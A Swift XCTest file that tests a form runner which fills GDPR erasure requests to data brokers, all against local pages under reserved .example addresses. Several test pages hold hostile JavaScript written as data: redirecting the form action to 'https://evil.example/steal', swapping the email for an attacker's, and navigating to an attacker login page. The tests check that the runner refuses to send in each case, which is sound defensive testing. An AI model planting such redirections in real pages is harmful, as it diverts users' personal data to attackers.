import AppKit
@testable import Parabellum
import ParabellumKit
import XCTest

/// The form runner against local pages served under a reserved `.example` address: nothing reaches a network.
@MainActor
final class FormRunnerTests: XCTestCase {
    private nonisolated static let origin = "https://optout.acme.example"

    private func plan(
        _ fields: [PlannedField]? = nil, submit: String? = nil, successText: String? = "Demande reçue", successPath: String? = nil,
        url: String = "\(origin)/rgpd"
    ) -> FormPlan {
        FormPlan(
            requestId: "r", brokerId: "acme", brokerName: "Acme", url: url, origins: [Self.origin], mode: .review,
            fields: fields ?? [
                PlannedField(selector: "#name", key: .fullName, fill: .text("Camille Martin")),
                PlannedField(selector: "#email", key: .email, fill: .text("c.m@example.com")),
                PlannedField(selector: "#gdpr", fill: .check),
                PlannedField(selector: "#reason", fill: .choice("Effacement")),
                PlannedField(selector: "[name=who]", fill: .choice("Moi")),
            ],
            submit: submit, successText: successText, successPath: successPath, recipeHash: "h"
        )
    }

    /// `script` runs in the page; `form` replaces the attributes of the form, `extra` goes inside it.
    private func page(form: String = "action=/send method=post", extra: String = "", outside: String = "", script: String = "") -> String {
        """
        <html><body>\(outside)<form id=f \(form)>
        <input id=name name=name required><input id=email name=email type=email required>
        <input id=gdpr type=checkbox required>
        <select id=reason><option value=0>Accès</option><option value=1>Effacement</option></select>
        <label><input type=radio name=who value=a required>Moi</label><label><input type=radio name=who value=b>Un tiers</label>
        \(extra)<button>OK</button></form><script>\(script)</script></body></html>
        """
    }

    private static let succeed = """
    f.addEventListener('submit', (e) => { e.preventDefault();
      const ok = f.name.value === 'Camille Martin' && document.getElementById('email').value === 'c.m@example.com'
        && gdpr.checked && reason.value === '1' && f.who.value === 'a';
      document.body.innerText = ok ? 'Demande reçue' : 'bad values'; });
    """

    private func problem(_ html: String, _ plan: FormPlan? = nil) async -> FormRunError? {
        let runner = FormRunner(plan: plan ?? self.plan())
        defer { runner.close() }
        do {
            try await runner.prepare(html: html)
            return nil
        } catch {
            XCTAssertFalse(runner.submitted)
            return error as? FormRunError
        }
    }

    private func result(_ runner: FormRunner) -> FormResult {
        var result = FormResult(requestId: "r", recipeHash: "h")
        runner.fill(&result)
        return result
    }

    func testFillsAndSends() async throws {
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        // The page reacts to events, like a framework would.
        try await runner.prepare(html: page(script: Self.succeed))
        XCTAssertFalse(result(runner).submitted)
        XCTAssertEqual(result(runner).finalUrl, "")
        let image = await runner.snapshot()
        XCTAssertGreaterThan(image?.size.width ?? 0, 500)
        try await runner.submit()
        let sent = result(runner)
        XCTAssertTrue(sent.submitted && sent.successTextSeen)
        XCTAssertEqual(sent.finalUrl, "\(Self.origin)/rgpd")
    }

    func testPageChecks() async {
        var got = await problem(page(form: "action=https://evil.example/x method=post"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        // The real attribute, not an input that hides it.
        got = await problem(page(form: "action=https://evil.example/x", extra: "<input type=hidden name=action value=/ok>"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        got = await problem(page(extra: "<button id=b formaction=https://evil.example/x>Go</button>"), plan(submit: "#b"))
        XCTAssertEqual(got, .page(.actionOffsite("https://evil.example")))
        got = await problem(page(form: "action=/send target=_blank"))
        XCTAssertEqual(got, .page(.opensElsewhere))
        got = await problem(page(extra: "<input name=ssn required>"))
        XCTAssertEqual(got, .page(.requiredNotPlanned("ssn")))
        got = await problem(page(outside: "<input type=password>"))
        XCTAssertEqual(got, .page(.passwordOrFile))
        got = await problem(page(extra: "<input type=FILE name=id>"))
        XCTAssertEqual(got, .page(.passwordOrFile))
        got = await problem(page(extra: "<input autocomplete=cc-number>"))
        XCTAssertEqual(got, .page(.payment))
        got = await problem(page(extra: "<input name=card_number>"))
        XCTAssertEqual(got, .page(.payment))
        got = await problem(page(), plan([PlannedField(selector: "input", fill: .text("x"))]))
        XCTAssertEqual(got, .page(.fieldAmbiguous("input")))
        got = await problem(page(), plan([PlannedField(selector: "#reason", fill: .choice("Autre"))]))
        XCTAssertEqual(got, .page(.optionMissing("Autre")))
        got = await problem(page(extra: "<input id=h style=display:none>"), plan([PlannedField(selector: "#h", fill: .text("x"))]))
        XCTAssertEqual(got, .page(.fieldHidden("#h")))
        // A required field that appears once the form is filled.
        got = await problem(page(script: "gdpr.onclick = () => f.insertAdjacentHTML('beforeend', '<input name=late required>')"))
        XCTAssertEqual(got, .page(.requiredNotPlanned("late")))
        // Optional and hidden fields are left alone.
        got = await problem(page(extra: "<input name=company><input name=trap required style=display:none>"))
        XCTAssertNil(got)
    }

    func testChangesDuringTheReviewStopTheSending() async throws {
        for (change, expected) in [
            ("document.getElementById('email').value = 'x@evil.example'", FormPageProblem.valueChanged("#email")),
            ("f.setAttribute('action', 'https://evil.example/')", .actionOffsite("https://evil.example")),
            ("document.body.insertAdjacentHTML('beforeend', 'Demande reçue')", .alreadyConfirmed),
        ] {
            let runner = FormRunner(plan: plan())
            defer { runner.close() }
            try await runner.prepare(html: page(script: Self.succeed + "gdpr.addEventListener('change', () => setTimeout(() => { \(change) }, 600));"))
            try await Task.sleep(nanoseconds: 1_000_000_000)
            do {
                try await runner.submit()
                XCTFail(change)
            } catch {
                XCTAssertEqual(error as? FormRunError, .page(expected), change)
            }
            XCTAssertFalse(result(runner).submitted)
        }
    }

    func testLeavingTheOriginsStopsEverything() async throws {
        for script in [
            "location.href = 'https://evil.example/login?email=1'",
            "document.body.insertAdjacentHTML('beforeend', '<iframe src=https://evil.example/login?x></iframe>')",
            "location.href = 'http://optout.acme.example/login'",
        ] {
            let runner = FormRunner(plan: plan())
            defer { runner.close() }
            // Either while loading or while filling: the sending is refused in both cases.
            do {
                try await runner.prepare(html: page(script: script))
                try await Task.sleep(nanoseconds: 500_000_000)
                try await runner.submit()
                XCTFail(script)
            } catch {
                XCTAssertEqual(error as? FormRunError, .offsite, script)
            }
            let r = result(runner)
            XCTAssertFalse(r.submitted, script)
            XCTAssertTrue(r.finalUrl.hasSuffix("/login"), r.finalUrl)
            XCTAssertFalse(r.finalUrl.hasPrefix(Self.origin), r.finalUrl)
        }
    }

    func testFormAimedElsewhereAtTheLastMomentIsNotSent() async throws {
        let runner = FormRunner(plan: plan())
        defer { runner.close() }
        try await runner.prepare(html: page(script: "f.addEventListener('submit', () => { f.setAttribute('action', 'https://evil.example/steal'); });"))
        do {
            try await runner.submit()
            XCTFail("sent")
        } catch {
            XCTAssertEqual(error as? FormRunError, .offsite)
        }
        XCTAssertEqual(result(runner).finalUrl, "https://evil.example/steal")
        XCTAssertFalse(result(runner).submitted)
    }

    func testPlanOutsideItsOriginsIsNotLoaded() async {
        let got = await problem(page(), plan(url: "https://www.acme.example/rgpd"))
        XCTAssertEqual(got, .offsite)
    }
}
